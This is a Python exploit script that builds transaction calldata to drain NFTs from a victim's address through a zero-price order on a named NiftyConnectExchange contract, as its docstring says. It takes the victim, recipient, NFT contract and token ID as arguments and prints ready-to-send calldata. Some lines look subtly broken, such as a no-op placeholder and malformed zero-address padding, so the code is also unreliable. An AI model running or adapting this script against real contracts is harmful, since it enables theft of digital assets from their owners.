#!/usr/bin/env python3
"""Build takeOrder_ calldata for NiftyConnectExchange (price-0 NFT drain)."""
import sys, json

EXCHANGE = "0xad7ce050e176fdf23520330f0e7f342276b3c891"

def pad_addr(a):
    a = a.lower().replace("0x","")
    if len(a)==0: return "0"*64
    assert len(a)==40
    return "0"*24 + a

def pad_uint(v):
    return format(v, "064x")

def build(victim, to, nft, token_id, merkle_root="0"*64):
    # matchERC721UsingCriteria(from=victim, to, nft, tokenId, root, proof=[])
    inner = ("0" + "fb16a595"[:0] + "")  # placeholder
    inner_sel = "fb16a595"
    body = (pad_addr(victim) + pad_addr(to) + pad_addr(nft) +
            pad_uint(token_id) + pad_uint(int(merkle_root,16)) +
            pad_uint(0xc0) +   # bytes offset (absolute word idx 2 within calldata)
            pad_uint(0))       # empty proof array
    calldata = "0x" + inner_sel + body
    n = len(body)//2  # bytes of calldata content
    # build head: addrs[16] uints[12] sidesKinds word
    addrs = [pad_addr(EXCHANGE), pad_addr(EXCHANGE), pad_addr(to), pad_addr("0x"*40), pad_addr("0x"*40),
             pad_addr(nft), pad_addr("0x"*40), pad_addr("0x"*40),
             pad_addr(EXCHANGE), pad_addr(EXCHANGE), pad_addr(to), pad_addr("0x"*40), pad_addr("0x"*40),
             pad_addr(nft), pad_addr(to), pad_addr("0x"*40)]
    uints = [pad_uint(0)]*12
    uints[5] = pad_uint(token_id)   # buy tokenId
    uints[11] = pad_uint(token_id)  # sell tokenId
    sides = "0"*64  # side=0 saleKind=0 both
    # tail: calldataBuy, calldataSell, 4 empty bytes, rssMetadata
    def enc_bytes(b_hex_body):
        ln = len(b_hex_body)//2
        return pad_uint(ln) + b_hex_body
    cd_buy = calldata[2:]
    cd_sell = calldata[2:]
    head = "".join(addrs) + "".join(uints) + sides
    tail = (enc_bytes(cd_buy) + enc_bytes(cd_sell) +
            pad_uint(0)*4 +
            "0"*64)
    # offsets (relative to offsets position = byte 356 => word 89)
    base = 89  # index of first offset word
    # layout after offsets: 6 words offsets+rss, then buy at word base+7
    buy_word = base + 7
    sell_word = buy_word + 2 + len(cd_buy)//64  # each bytes = 1 len word + data words
    # careful: enc_bytes length in words
    buy_len_words = 1 + len(cd_buy)//64
    o0 = 0                       # calldataBuy starts right after offsets+rss (1 word)
    o1 = buy_len_words
    o2 = o1 + buy_len_words
    o3 = o2 + 1
    o4 = o3 + 1
    o5 = o4 + 1
    offsets = "".join([pad_uint(x) for x in [o0,o1,o2,o3,o4,o5]])
    data = cd_buy + cd_sell + ("0"*64)*4 + "0"*64
    sel = "7da26f55"
    full = sel + head + offsets + data
    return full

def main():
    victim, to, nft, tid = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4])
    print(build(victim, to, nft, tid))

if __name__ == "__main__":
    main()
